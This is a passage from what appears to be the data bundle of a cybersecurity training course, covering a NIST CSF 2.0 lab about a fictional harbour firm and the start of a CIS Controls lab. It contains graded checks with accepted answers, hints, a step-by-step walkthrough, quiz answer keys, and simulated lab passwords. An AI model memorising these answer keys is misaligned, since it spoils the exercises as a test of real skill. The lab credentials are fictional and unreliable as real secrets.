`}],frames:{resume:{now:{csf:{now:!0}},goal:{csf:{goal:!0}},plan:{csf:{plan:["aa","ma","rr"]}}},data:{csf:"~/csf/core.csv"},lanes:[{id:"six",title:"Six functions",lead:"Eleven things that happen in a company. To which function of the CSF does each one belong?",cols:[{id:"GV",t:"Govern"},{id:"ID",t:"Identify"},{id:"PR",t:"Protect"},{id:"DE",t:"Detect"},{id:"RS",t:"Respond"},{id:"RC",t:"Recover"}],count:!1,cards:[{id:"who",t:"Mary decides who is responsible for security",want:"GV",no:"Who decides, and how much risk do we accept? This is steering, not technique."},{id:"sup",t:"The contract with the software supplier says how he must report a breach",want:"GV",no:"Rules for suppliers belong to steering since version 2.0: GV.SC."},{id:"inv",t:"A list of all computers",want:"ID",no:"You find out what you have."},{id:"risk",t:"A meeting about what could happen to the cranes",want:"ID",no:"You find out which risks there are."},{id:"mfa",t:"Second proof at the sign-in",want:"PR",no:"It stands in the way of an attacker."},{id:"train",t:"Training for all colleagues",want:"PR",no:"In the CSF this is Awareness and Training, PR.AT."},{id:"copy",t:"A backup is made every night",want:"PR",no:"Careful: making backups is prevention, PR.DS. Using them is something else."},{id:"alarm",t:"An alarm for strange sign-ins",want:"DE",no:"It notices something."},{id:"cut",t:"The infected laptop is taken off the network",want:"RS",no:"An incident is running, and you limit it."},{id:"tell",t:"The authority is informed within 72 hours",want:"RS",no:"This is communication during an incident, RS.CO."},{id:"back",t:"The files come back from the backup",want:"RC",no:"Now the backup is used. The company comes back to normal."}]}],csf:{plan:3,file:"~/profile.csv",lead:"Nine outcomes. For each one, read what Mary has found out, and choose the current state and the goal.",planLead:"Choose three outcomes for this quarter. The largest gap is not always the first one. Read the prices, and remember what the insurer wrote.",items:[{id:"rr",outcome:"GV.RR-02",name:"Who is responsible",facts:"Martin takes care of security beside his other work. Nobody has ever written that down. When he was ill in August, nobody knew who decides.",need:"One name, one deputy, and Mary has signed it.",now:[0,1],goal:[2,3],price:"Price: one hour of Mary.",no:{now:"Is it established, communicated and understood? Nobody has written it down."}},{id:"am",outcome:"ID.AM-01",name:"List of computers",facts:"There is a list, from March. Compare it with the network: `~/evidence`. Some computers are missing in it.",need:"Whoever does not know a computer does not update it. A list that is checked every month is enough.",now:[1],goal:[2,3],price:"Price: half a day, then one hour a month.",no:{now:"There is a list, so it is more than nothing. But is it right? Compare it with the network."}},{id:"aa",outcome:"PR.AA-03",name:"Sign-in",facts:"A second proof is needed for the mail service. It is not needed for the remote access and for the accounts of the administrators.",need:"The insurer writes: without a second proof for remote access, no contract.",now:[1],goal:[3],price:"Price: 1,900 pounds, two weeks.",no:{now:"For one service yes, for the two most dangerous ones no.",goal:"The insurer demands it. Mostly is not enough here."}},{id:"at",outcome:"PR.AT-01",name:"Training",facts:"In 2024 there was one afternoon about passwords. Eleven of 24 people were there.",need:"Everybody should recognise a false mail and know whom to call. Two hours a year.",now:[0,1],goal:[2,3],price:"Price: 1,200 pounds a year."},{id:"ds",outcome:"PR.DS-11",name:"Backups",facts:"A backup of the file server every night. One failed in September and was repeated. Look into `~/evidence/backup.log`: was a restore ever tested?",need:"The company cannot work without the bookings. It must stay as good as it is.",now:[3],goal:[3],price:"Price: nothing new.",no:{now:"Created, protected, maintained, tested. Search the log for the word restore.",goal:"Without the bookings nothing works. Do you want to become worse here?"},yes:{now:"Made every night, tested on 14 September, with a protocol. That is evidence."}},{id:"ps",outcome:"PR.PS-02",name:"Updates",facts:"Laptops get updates by themselves, and Martin has a report about it every month. The two servers are done by hand, sometimes later. The machine control of crane 1 has been too old for updates since 2023, and nobody has a plan for it.",need:"Servers within two weeks. For crane 1 a plan until next summer.",now:[1,2],goal:[2,3],price:"Price: 600 pounds, crane 1 not included."},{id:"cm",outcome:"DE.CM-01",name:"Watching the network",facts:"The firewall writes a log. Nobody has looked into it since it was installed. There is no alarm.",need:"At least three alarms that reach somebody, also on weekends.",now:[0,1],goal:[2,3],price:"Price: 2,400 pounds a year.",no:{now:"The log is there, but monitored means that somebody looks."}},{id:"ma",outcome:"RS.MA-01",name:"Plan for an incident",facts:"There is no plan. Everybody would call Martin. The telephone number of the bank and of the lawyer is in the head of Mary.",need:"The insurer writes: two pages with names and telephone numbers, also on paper, and one exercise a year.",now:[0],goal:[2,3],price:"Price: two afternoons.",no:{now:"Everybody would call Martin. Is that a plan?"}},{id:"co",outcome:"RC.CO-03",name:"Talking during the recovery",facts:"During the power cut in June, customers called for five hours, and nobody could tell them anything.",need:"One person informs the customers, with a prepared text.",now:[0],goal:[1,2,3],price:"Price: one afternoon."}]}},risk:{mail:{messages:[{id:"insurer",name:"Harbour Mutual",addr:"cyber@harbour-mutual.example",date:"Wed 18 Nov 2026 08:05",subject:"Your contract for next year",why:"This mail is genuine.",body:`Dear Harbourline,

please send us two profiles: today, and in a year. **Two points are conditions for the contract:**

- a second proof for every access from outside,
- a written plan for incidents.

Everything else you decide yourselves.

Harbour Mutual`},{id:"ask",name:"Harbour Mutual",addr:"cyber@harbour-mutual.example",date:"Wed 18 Nov 2026 11:30",after:"csf.plan ~ /\\S+ \\S+ \\S+/ && csf.plan.aa && csf.plan.ma",subject:"One question about your profile",why:"This mail is genuine.",body:`Thank you, this is clear and readable.

One question: at several points you write "No" or "Partly". Other customers send us profiles in which everything is green. **Why should we believe yours?**

Harbour Mutual`,replies:[{id:"sorry",label:"We can change it to green",text:'We are sorry. If it helps, we can change these points to "Mostly".',then:"Harbour Mutual: Please do not. If something happens and it was not true, we do not pay."},{id:"proof",label:"Because there is evidence for every point",text:"For every point we have written down how we know it: a log, a list, a date. For the gaps there is a plan with three points until March and a name behind each of them. You can check all of it.",then:"Harbour Mutual: This is the best answer that we got this year. The contract is on its way."},{id:"cert",label:"We are certified for the CSF",text:"Because we are certified for the NIST CSF.",then:"Harbour Mutual: NIST does not give such certificates. Would you like to tell us once more?"}]}]},dossier:{title:"Questions about the CSF",judge:"Your answer",empty:"Choose a question.",items:[{id:"tier",name:"Which tier are we?",sub:"The four tiers of the CSF",tabs:[{t:"The tiers",kind:"table",head:["Tier","Name","In short"],rows:[["1","Partial","Case by case, when something happens. Nobody has written it down"],["2","Risk Informed","The management knows the risks and agrees, but there is no rule for the whole company"],["3","Repeatable","Written rules, which are followed everywhere and renewed regularly"],["4","Adaptive","The company learns from every incident, and security is part of every decision"]]},{t:"Harbourline",body:"Martin does it beside his work. Nothing is written down, except for the backups. When something happens, everybody calls him. Mary has begun to deal with it this week."}],ask:[{id:"d",label:"Which tier fits today?",options:["Tier 1, Partial","Tier 2, Risk Informed","Tier 3, Repeatable","Tier 4, Adaptive"],want:["Tier 1, Partial"],yes:"And that is no shame. In March, with signed responsibilities, it can be tier 2.",no:"What is written down, and what happens case by case?"}]},{id:"three",name:"Everything to the highest level?",sub:"An idea of Owen",tabs:[{t:"Owen",body:'"Let us write "Yes, and checked" as the goal everywhere. Then we have the best profile of all."'}],ask:[{id:"d",label:"What do you say?",options:["Good idea, more is always better","The goal follows from the need and from the money. A goal that nobody can reach helps nobody","Goals are not part of the CSF"],want:["The goal follows from the need and from the money. A goal that nobody can reach helps nobody"],no:"Who pays for it, and which risk becomes smaller?"}]},{id:"order",name:"One after the other?",sub:"Martin",tabs:[{t:"Martin",body:'"So we do Govern in the first year, Identify in the second, Protect in the third ..."'}],ask:[{id:"d",label:"Is that how it is meant?",options:["Yes, the functions are steps","No, all six run at the same time, all year","Yes, but one may leave out Recover"],want:["No, all six run at the same time, all year"],yes:"That is why they are drawn as a wheel. An attack does not wait until you have reached the year of Respond.",no:"Look at the picture in the Core. Is it a staircase?"}]}]}}},checks:[{id:"core",title:"Read the Core: open all six functions in **CSF Profile**",type:"simulated_state",condition:"csf.open.GV && csf.open.ID && csf.open.PR && csf.open.DE && csf.open.RS && csf.open.RC",see:{t:"The six functions",id:"s-the-six-functions"},near:[{k:"if",cond:"csf.open.ID && csf.open.PR && csf.open.DE && csf.open.RS && csf.open.RC",html:"One is missing: Govern, in the middle of the wheel."},{k:"if",cond:"csf.open.GV",html:"Go on with the parts around the middle."}],hints:["The wheel is in the window <code>CSF Profile</code>, tab <code>The Core</code>.","Click on each of the six parts, also on the one in the middle.","Govern, Identify, Protect, Detect, Respond, Recover."],learnHtml:"Before you rate a company, read what the framework demands. You do not have to remember all of it. Click through the six functions, read the sentence at the top of each, and open one or two categories that make you curious.",answer:{steps:["Govern, Identify, Protect, Detect, Respond, Recover."]},titleHtml:"Read the Core: open all six functions in <strong>CSF Profile</strong>"},{id:"six",title:"Eleven things that happen in a company. Sort them on the **Sorting Board**",type:"simulated_state",condition:"lane.six == ok",see:{t:"The six functions",id:"s-the-six-functions"},near:[{k:"if",cond:"lane.six.copy == RC",html:"Making a backup is prevention. It happens long before anything is broken."},{k:"if",cond:"lane.six.n >= 9",html:"Nearly. Look at the red cards."}],hints:["Steering, knowing, preventing, noticing, acting, coming back.","Two cards are about backups. One is about making them, the other one about using them.","Govern: Mary decides, contract. Identify: list, meeting. Protect: second proof, training, backup every night. Detect: alarm. Respond: laptop off the network, authority. Recover: files come back."],learnHtml:"Now the other way round: from daily work to the framework. This is what you do when you talk with people in a company. They never say &quot;PR.AT&quot;. They tell you that there was training in spring.",answer:{steps:["Govern: Mary decides, contract.","Identify: list, meeting.","Protect: second proof, training, backup every night.","Detect: alarm.","Respond: laptop off the network, authority.","Recover: files come back."]},titleHtml:"Eleven things that happen in a company. Sort them on the <strong>Sorting Board</strong>"},{id:"count",title:"How many outcomes (subcategories) does the whole Core have?",detail:"The wheel shows them for each function. The whole list is in `~/csf/core.csv`, with one line as a heading",type:"answer_submitted",prompt:"Number",accept:["106"],see:{t:"Reading the numbers",id:"s-reading-the-numbers"},near:[{k:"ans",v:"107",html:"The first line of the file is a heading."},{k:"ans",v:"22",html:"These are the categories. How many subcategories?"},{k:"prog",name:"wc"}],hints:["The wheel shows the number of subcategories for each function. Add them up, or let the computer count.","<code>tail -n +2 ~/csf/core.csv | wc -l</code> counts all lines without the heading.","There are <strong>106</strong>."],learnHtml:"How large is this framework really? Many people are afraid of it, because they have only heard its name. Count it. Then compare it with the hundreds of techniques of ATT&amp;CK.",answer:{v:"106"},titleHtml:"How many outcomes (subcategories) does the whole Core have?",detailHtml:"The wheel shows them for each function. The whole list is in <code>~/csf/core.csv</code>, with one line as a heading"},{id:"find",title:"Which number has the outcome about creating, protecting, maintaining and testing backups?",type:"answer_submitted",prompt:"XX.XX-00",accept:["PR.DS-11"],see:{t:"Reading the numbers",id:"s-reading-the-numbers"},near:[{k:"ans",v:"RC.RP-03",html:"This one is about checking a backup before you use it. We look for creating and testing."},{k:"ans",v:"PR.DS",html:"This is the category. Write the whole number of the outcome."},{k:"prog",name:"grep"}],hints:["The outcome contains the word backups.","<code>grep -i &#39;backups&#39; ~/csf/core.csv</code> finds two or three lines. Which one is about creating and testing?","It is <strong>PR.DS-11</strong>: Backups of data are created, protected, maintained, and tested."],learnHtml:"You want to know what the framework says about backups. You could open one category after the other. But you have the list as a file, and you can search. Notice the last word of the outcome. It is the one that most companies forget.",answer:{v:"PR.DS-11"},titleHtml:"Which number has the outcome about creating, protecting, maintaining and testing backups?"},{id:"list",title:"Now the evidence. How many computers were in the network yesterday, but are missing in the inventory?",detail:"`~/evidence/inventory.csv` and `~/evidence/network.log`",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Evidence before opinion",id:"s-evidence-before-opinion"},near:[{k:"ans",v:"2",html:"Two computers of the list were not in the network yesterday. We look for the other direction."},{k:"ans",v:"5",html:"These are the differences in both directions. Only those that are missing in the inventory."},{k:"prog",name:"comm"},{k:"prog",name:"diff"}],hints:["You need two sorted lists of names. <code>cut -d, -f1</code> takes the first column of the inventory, <code>awk &#39;{print $3}&#39;</code> the names from the log.","<code>comm -13 &lt;(first list) &lt;(second list)</code> shows what is only in the second one. The lesson has the whole command.","<strong>3</strong> are missing: WS-25, NAS-YARD and PRN-3."],learnHtml:"Mary says: &quot;We have a list of all computers.&quot; It is from March. The network knows better, because every computer that wants an address must report. Put both lists next to each other: which names are only in the second one?",answer:{v:"3"},titleHtml:"Now the evidence. How many computers were in the network yesterday, but are missing in the inventory?",detailHtml:"<code>~/evidence/inventory.csv</code> and <code>~/evidence/network.log</code>"},{id:"tested",title:"On which day was it last tested whether the backup can be restored?",type:"answer_submitted",prompt:"YYYY-MM-DD",accept:["2026-09-14","14 September 2026","14 September"],see:{t:"Evidence before opinion",id:"s-evidence-before-opinion"},near:[{k:"ans",v:"2026-11-17",html:"This is the last backup. When was a restore tested?"},{k:"prog",name:"grep"}],hints:["A test means that somebody has restored files and compared them.","<code>grep restore ~/evidence/backup.log</code>","On <strong>2026-09-14</strong>, 40 files, with a protocol."],learnHtml:"A backup that nobody has ever tried to bring back is a hope. Look into the log of the last months. Among all the nights with &quot;ok&quot; there is one line of another kind.",answer:{v:"2026-09-14"},titleHtml:"On which day was it last tested whether the backup can be restored?"},{id:"now",title:"**Our profile**: choose the current state for all nine outcomes",type:"simulated_state",condition:"csf.now == 9",see:{t:"Evidence before opinion",id:"s-evidence-before-opinion"},near:[{k:"if",cond:"csf.now >= 7",html:"Nearly all of them. Look for the red text."},{k:"if",cond:"csf.ds.now < 3",html:"The backups are better than you think. You have found the test yourself."}],hints:["Second tab, <code>Our profile</code>. Choose an outcome, read <code>What we found</code>, then choose the current state.","Only one of the nine is done and checked. Two have nothing at all.","Who is responsible: No or Partly. List of computers: Partly. Sign-in: Partly. Training: No or Partly. Backups: Yes, and checked. Updates: Partly or Mostly. Watching the network: No or Partly. Plan: No. Talking: No."],learnHtml:"Now rate the nine points. Read what Mary has found out, and be neither kind nor strict. Ask each time: how do we know that? If a sentence does not fit the evidence, the program tells you so.",answer:{steps:["Who is responsible: No or Partly.","List of computers: Partly.","Sign-in: Partly.","Training: No or Partly.","Backups: Yes, and checked.","Updates: Partly or Mostly.","Watching the network: No or Partly.","Plan: No.","Talking: No."]},titleHtml:"<strong>Our profile</strong>: choose the current state for all nine outcomes"},{id:"goal",title:"And the goal for all nine",type:"simulated_state",condition:"csf.goal == 9",see:{t:"From two profiles to a plan",id:"s-from-two-profiles-to-a-plan"},near:[{k:"if",cond:"csf.aa.goal == 2",html:"The insurer demands the second proof for every access from outside. Mostly is not enough."},{k:"if",cond:"csf.goal >= 7",html:"Nearly all of them. Look for the red text."}],hints:["For most points, <code>Mostly</code> is a good goal.","Two points must be at the top: the one that the insurer demands without exception, and the one that is there already.","Sign-in and Backups: <code>Yes, and checked</code>. All others: <code>Mostly</code>."],learnHtml:"And where should Harbourline be in a year? The easy answer is &quot;everything perfect&quot;. It is also a wrong one, because nobody can pay for it. Read below each point what the company needs.",answer:{steps:["Sign-in and Backups: <code>Yes, and checked</code>.","All others: <code>Mostly</code>."]},titleHtml:"And the goal for all nine"},{id:"none",title:"At which outcome is there no gap at all?",detail:"Third tab, *Gaps and plan*",type:"answer_submitted",prompt:"Number of the outcome",accept:["PR.DS-11","backups"],see:{t:"From two profiles to a plan",id:"s-from-two-profiles-to-a-plan"},near:[{k:"ans",v:"PR.AA-03",html:"There is a gap of two here. Look for the one without a gap."}],hints:["Third tab, <code>Gaps and plan</code>. The points are sorted by the size of the gap.","Look at the last one.","It is <strong>PR.DS-11</strong>, Backups."],learnHtml:"The program has calculated the gaps for you. At most points there is work to do. At one there is none, and this deserves a sentence in the report as well: Martin has done good work there for months, and nobody has noticed it.",answer:{v:"PR.DS-11"},titleHtml:"At which outcome is there no gap at all?",detailHtml:"Third tab, <em>Gaps and plan</em>"},{id:"plan",title:"Choose three outcomes for this quarter, so that the insurer signs",detail:"His letter is in the **Mailbox**",type:"simulated_state",condition:"csf.plan.aa && csf.plan.ma && csf.plan ~ /\\S+ \\S+ \\S+/",see:{t:"From two profiles to a plan",id:"s-from-two-profiles-to-a-plan"},near:[{k:"if",cond:"csf.plan.aa && csf.plan.ma",html:"Two are right. Now add a third one of your choice."},{k:"if",cond:"csf.plan.aa",html:"The second proof is right. What is the other condition of the insurer?"},{k:"if",cond:"csf.plan.ma",html:"The plan is right. What is the other condition of the insurer?"}],hints:["Read the letter of Harbour Mutual in the Mailbox once more. Two points are not negotiable.","A second proof is <code>Sign-in</code>. A written plan is <code>Plan for an incident</code>. The third one is your choice.","<code>Sign-in</code>, <code>Plan for an incident</code>, and for example <code>Who is responsible</code>: it costs an hour, and without it the other two will not get done."],learnHtml:"Nine points, eight gaps, and Mary can do three things until spring. What comes first? It is not only the size that counts. Somebody has sent conditions, and one thing costs only an hour.",answer:{steps:["<code>Sign-in</code>, <code>Plan for an incident</code>, and for example <code>Who is responsible</code>: it costs an hour, and without it the other two will not get done."]},titleHtml:"Choose three outcomes for this quarter, so that the insurer signs",detailHtml:"His letter is in the <strong>Mailbox</strong>"},{id:"asks",title:"Three questions of your colleagues: answer them in **Questions about the CSF**",type:"simulated_state",condition:"case.solved == 3",see:{t:"What the CSF is not",id:"s-what-the-csf-is-not"},near:[{k:"if",cond:"case.tier == open",html:"Read the second tab: what is written down, and what happens case by case?"},{k:"if",cond:"case.solved == 2",html:"Two are right. One is left."}],hints:["Open <code>Questions about the CSF</code>. The first entry has two tabs.","Is anything written down at Harbourline? Must all goals be at the top? Is the wheel a staircase?","Tier 1, Partial. The goal follows from the need and from the money. All six run at the same time."],learnHtml:"Whoever brings a framework into a company gets questions. Three of them come nearly always. Good answers save you months of work in the wrong direction.",answer:{steps:["Tier 1, Partial.","The goal follows from the need and from the money.","All six run at the same time."]},titleHtml:"Three questions of your colleagues: answer them in <strong>Questions about the CSF</strong>"},{id:"reply",title:"The insurer has read your profile. Answer his question",type:"simulated_state",condition:"mail.ask.reply == proof",see:{t:"Evidence before opinion",id:"s-evidence-before-opinion"},near:[{k:"if",cond:"mail.ask.reply == cert",html:"There is no such certificate. Choose again."},{k:"if",cond:"mail.ask.reply == sorry",html:"Then you have no contract in the case of damage. Choose again."}],hints:["The mail came after you had chosen the plan.","You did not guess. For each point you have a log, a list or a date.","<code>Because there is evidence for every point</code>."],learnHtml:"The insurer has read your two pages, and asks a surprising question. He sees profiles every day in which everything is green. Yours has holes. What makes it better than the others?",answer:{steps:["<code>Because there is evidence for every point</code>."]},titleHtml:"The insurer has read your profile. Answer his question"}],flags:[],quiz:[{id:"q1",prompt:"Which function came with version 2.0 of the CSF, and stands in the middle of the wheel?",options:["Govern","Recover","Improve","Identify"],correct:0,explanation:"Govern: who decides, which risks do we accept, what do we demand from suppliers. It steers the other five.",promptHtml:"Which function came with version 2.0 of the CSF, and stands in the middle of the wheel?",optionsHtml:["Govern","Recover","Improve","Identify"],explHtml:"Govern: who decides, which risks do we accept, what do we demand from suppliers. It steers the other five."},{id:"q2",prompt:"What does PR.DS-11 mean?",options:["Function Protect, category Data Security, outcome 11","Priority 11 of the data security","The eleventh version of the document, published for private companies","Protect, on day 11 of the month"],correct:0,explanation:"The two first letters are the function, the next two the category. The numbers have gaps, because old outcomes were moved.",promptHtml:"What does PR.DS-11 mean?",optionsHtml:["Function Protect, category Data Security, outcome 11","Priority 11 of the data security","The eleventh version of the document, published for private companies","Protect, on day 11 of the month"],explHtml:"The two first letters are the function, the next two the category. The numbers have gaps, because old outcomes were moved."},{id:"q3",prompt:"Making backups is Protect. Which function is it when you use them after an attack?",options:["Respond","Recover","Govern","Detect"],correct:1,explanation:"Recover brings back the operation of the company. The backup itself was made long before.",promptHtml:"Making backups is Protect. Which function is it when you use them after an attack?",optionsHtml:["Respond","Recover","Govern","Detect"],explHtml:"Recover brings back the operation of the company. The backup itself was made long before."},{id:"q4",prompt:"A colleague rates an outcome as done. What do you ask?",options:["Who had the idea?","Whether all other companies in the harbour have already done it as well","How do we know that?","Nothing, he will know it"],correct:2,explanation:"A log, a list, a date, a protocol. A profile without evidence is a wish.",promptHtml:"A colleague rates an outcome as done. What do you ask?",optionsHtml:["Who had the idea?","Whether all other companies in the harbour have already done it as well","How do we know that?","Nothing, he will know it"],explHtml:"A log, a list, a date, a protocol. A profile without evidence is a wish."},{id:"q5",prompt:"What is a target profile?",options:["The profile of the best company in the industry","The list of the attackers","The state that the company wants to reach, chosen by risk and money","A certificate of NIST that is valid for one year and must be paid"],correct:2,explanation:"The difference between the current and the target profile is the gap. From the gaps comes a plan with priorities.",promptHtml:"What is a target profile?",optionsHtml:["The profile of the best company in the industry","The list of the attackers","The state that the company wants to reach, chosen by risk and money","A certificate of NIST that is valid for one year and must be paid"],explHtml:"The difference between the current and the target profile is the gap. From the gaps comes a plan with priorities."}],groups:[{title:"Reading it",checks:["core","six","count","find"]},{title:"Evidence",checks:["list","tested"]},{title:"Two profiles",checks:["now","goal","none","plan"]},{title:"Explaining it",checks:["asks","reply"]}],walk:`<ol>
<li>CSF Profile, tab The Core: click on all six parts of the wheel.</li>
<li>Sorting Board: responsibilities and suppliers in Govern, list and meeting in Identify, second proof, training and making backups in Protect, alarm in Detect, laptop and authority in Respond, bringing back in Recover.</li>
<li><code>tail -n +2 ~/csf/core.csv | wc -l</code>: 106.</li>
<li><code>grep -i backups ~/csf/core.csv</code>: PR.DS-11.</li>
<li><code>comm</code> with both lists: 3 computers.</li>
<li><code>grep restore ~/evidence/backup.log</code>: 2026-09-14.</li>
<li>Current: only the backups are at &quot;Yes, and checked&quot;. Most others are at &quot;Partly&quot; or &quot;No&quot;.</li>
<li>Goal: &quot;Mostly&quot; is enough for many. The sign-in and the backups need &quot;Yes, and checked&quot;.</li>
<li>No gap: PR.DS-11.</li>
<li>Plan: Sign-in and Plan for an incident, because the insurer demands them, and a third one, for example Who is responsible.</li>
<li>Tier 1. The goal follows from need and money. All six run at the same time.</li>
<li>&quot;Because there is evidence for every point.&quot;</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The six functions, and how the framework is built</li>
<li>How to read a number such as PR.DS-11</li>
<li>How to rate a company with evidence</li>
<li>How a current and a target profile become a plan</li>
<li>What the framework does not want to be</li>
</ul>
<h2 id="s-a-framework-for-the-whole-company">A framework for the whole company</h2>
<p>ATT&amp;CK looks at attackers. The <strong>NIST Cybersecurity Framework</strong>, or <strong>CSF</strong>, looks at the company. It answers the question: <em>have we thought of everything?</em></p>
<p>NIST is an agency of the US government that makes standards. The first version of the CSF came in 2014, for power plants and other critical companies. Version <strong>2.0</strong> is from <strong>26 February 2024</strong>, and is meant for everybody: the baker, the hospital, the ministry. It has 32 pages, costs nothing, and is used all over the world.</p>
<p>It sets <strong>goals</strong>, called outcomes. It does not say how to reach them. &quot;Networks are monitored&quot; is an outcome. With which program, that is your decision.</p>
<h2 id="s-the-six-functions">The six functions</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Function</th>
<th>The question</th>
<th>Examples</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Govern</strong> (GV)</td>
<td>Who decides, and how much risk do we accept?</td>
<td>Responsibilities, rules, demands on suppliers</td>
</tr>
<tr>
<td><strong>Identify</strong> (ID)</td>
<td>What do we have, and what could happen to it?</td>
<td>List of computers, risk assessment</td>
</tr>
<tr>
<td><strong>Protect</strong> (PR)</td>
<td>How do we make it harder?</td>
<td>Sign-in, training, backups, updates</td>
</tr>
<tr>
<td><strong>Detect</strong> (DE)</td>
<td>How do we notice it?</td>
<td>Monitoring, looking at alarms</td>
</tr>
<tr>
<td><strong>Respond</strong> (RS)</td>
<td>What do we do when it happens?</td>
<td>Plan, limiting, informing</td>
</tr>
<tr>
<td><strong>Recover</strong> (RC)</td>
<td>How do we get back to normal?</td>
<td>Restoring, telling customers</td>
</tr>
</tbody></table></div>
<p><strong>Govern</strong> is new in version 2.0. In the picture it stands in the middle of the wheel, because it steers the other five.</p>
<p>The functions are <strong>not steps</strong>. All six run at the same time, all year.</p>
<p>One case leads many people astray: <em>making</em> a backup is Protect. <em>Using</em> it is Recover.</p>
<h2 id="s-reading-the-numbers">Reading the numbers</h2>
<p>The <strong>Core</strong> is the heart of the framework. It has three levels:</p>
<pre><code>PR            function       Protect
PR.DS         category       Data Security
PR.DS-11      subcategory    Backups of data are created, protected, maintained, and tested
</code></pre>
<p>There are 6 functions, 22 categories and 106 subcategories. The numbers have gaps: some outcomes of the older version have moved, and NIST did not use their numbers again.</p>
<p>The list is also a file here. A line has number, function, category, outcome:</p>
<pre><code>grep &#39;^DE&#39; ~/csf/core.csv                       everything about Detect
grep -i &#39;supplier&#39; ~/csf/core.csv               a word
tail -n +2 FILE | wc -l                         count lines without the heading
</code></pre>
<h2 id="s-evidence-before-opinion">Evidence before opinion</h2>
<p>A <strong>profile</strong> describes a company with the help of the Core. For every outcome you write how it is. And for every answer there is one question: <strong>how do we know that?</strong></p>
<ul>
<li>&quot;We have a list of all computers.&quot; When was it changed? Is it complete?</li>
<li>&quot;We have backups.&quot; When did somebody try to bring one back?</li>
<li>&quot;We monitor the network.&quot; Who looked into the log yesterday?</li>
</ul>
<p>Two lists can be compared with <code>comm</code>. It needs both of them sorted. With <code>-13</code> it shows only what is in the second list and not in the first:</p>
<pre><code>comm -13 &lt;(tail -n +2 ~/evidence/inventory.csv | cut -d, -f1 | sort) \\
         &lt;(awk &#39;{print $3}&#39; ~/evidence/network.log | sort)
</code></pre>
<p>The CSF does not say how to rate. Here we use four words: <em>No</em>, <em>Partly</em>, <em>Mostly</em>, <em>Yes, and checked</em>. Whoever writes &quot;yes&quot; without evidence lies to himself first.</p>
<h2 id="s-from-two-profiles-to-a-plan">From two profiles to a plan</h2>
<ul>
<li>The <strong>current profile</strong> says how it is today.</li>
<li>The <strong>target profile</strong> says how it should be. It follows from what the company needs, not from the wish to be the best.</li>
<li>The difference is the <strong>gap</strong>.</li>
</ul>
<p>A large gap is not automatically the first one to close. Look at three things: how large is the damage if nothing happens, what does it cost, and who demands it? A plan with one name and an hour of work can be worth more than an expensive program.</p>
<p>Do not take on twenty things. Three that are done are better than twenty that were begun.</p>
<h2 id="s-tiers">Tiers</h2>
<p>The CSF has four <strong>tiers</strong> that describe how a company deals with risk:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Tier</th>
<th>Name</th>
<th>In short</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td><strong>Partial</strong></td>
<td>Case by case, nothing written down</td>
</tr>
<tr>
<td>2</td>
<td><strong>Risk Informed</strong></td>
<td>The management knows and agrees, but there is no rule for everybody</td>
</tr>
<tr>
<td>3</td>
<td><strong>Repeatable</strong></td>
<td>Written rules, followed everywhere, renewed regularly</td>
</tr>
<tr>
<td>4</td>
<td><strong>Adaptive</strong></td>
<td>The company learns all the time</td>
</tr>
</tbody></table></div>
<p>They are no school marks. A small company can be right at tier 2.</p>
<h2 id="s-what-the-csf-is-not">What the CSF is not</h2>
<ul>
<li><strong>No certificate.</strong> NIST does not check companies and does not give a stamp. Who needs a certificate looks at ISO/IEC 27001.</li>
<li><strong>No law</strong> for private companies. But customers, insurers and some contracts ask for it.</li>
<li><strong>No instruction.</strong> For concrete measures you need something else, such as the CIS Controls in the next lab.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://nvlpubs.nist.gov/nistpubs/CSWP/NIST.CSWP.29.pdf" target="_blank" rel="noopener noreferrer">NIST CSWP 29: The NIST Cybersecurity Framework 2.0 (PDF)</a></li>
<li><a href="https://www.nist.gov/cyberframework/quick-start-guides" target="_blank" rel="noopener noreferrer">NIST: Quick start guides, also for small companies</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"09-cis-controls",title:"The CIS Controls, put to work",summary:"Eighteen controls, and a first group that even a company of twelve people can manage. This time you do not only read. You check Harbourline against five measures, with lists and commands, and you repair what does not fit on the server.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["cis controls","implementation groups","dormant accounts","passwords","log retention","updates","audit","awk"],objectives:["Explain the order of the CIS Controls and the three implementation groups","Check a company against a safeguard with real data","Lock dormant accounts and set the length of passwords","Calculate how long logs are kept and extend it","Turn a check into a short plan"],standards:{cis:["Control 1","Control 2","Control 4","Control 5","Control 6","Control 7","Control 8"],nist:["CSWP 29"],mitre_attack:["T1078"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],world:{admin:!0},apps:["terminal","lanes","dossier","files","editor","guide"],open:["terminal"],banner:!1,notify:{title:"First, second, third",body:"Paige: The harbour association wants to recommend the CIS Controls to its small members. They ask us to try the first group ourselves, before December. The lists are in the folder audit. The sudo password of files01 is shellschool.",icon:"terminal"},users:{dylan:{uid:1041,gecos:"Dylan Shaw",password:"Anchor-Rope-12"},summer:{uid:1042,gecos:"Summer intern 2026",password:"Ice-Cream-Pier-4"},jason:{uid:1043,gecos:"Jason Webb",password:"Yellow-Gate-31"}},files:[{path:"/home/learner/audit/README",age:0,content:`controls.csv    the 18 CIS Controls of version 8.1: how many safeguards, and how many of them in the first group
accounts.csv    all accounts of the company, with the last sign-in
programs.csv    programs on the laptops
allowed.txt     programs that we allow
laptops.csv     settings of the laptops. lock_after_minutes 0 means: never

Today is 18 November 2026. 45 days ago was 4 October.
`},{path:"/home/learner/audit/controls.csv",age:0,content:`number,name,safeguards,first_group
1,Inventory and Control of Enterprise Assets,5,2
2,Inventory and Control of Software Assets,7,3
3,Data Protection,14,6
4,Secure Configuration of Enterprise Assets and Software,12,7
5,Account Management,6,4
6,Access Control Management,8,5
7,Continuous Vulnerability Management,7,4
8,Audit Log Management,12,3
9,Email and Web Browser Protections,7,2
10,Malware Defenses,7,3
11,Data Recovery,5,4
12,Network Infrastructure Management,8,1
13,Network Monitoring and Defense,11,0
14,Security Awareness and Skills Training,9,8
15,Service Provider Management,7,1
16,Application Software Security,14,0
17,Incident Response Management,9,3
18,Penetration Testing,5,0
`},{path:"/home/learner/audit/accounts.csv",age:0,content:`account,belongs_to,last_signin
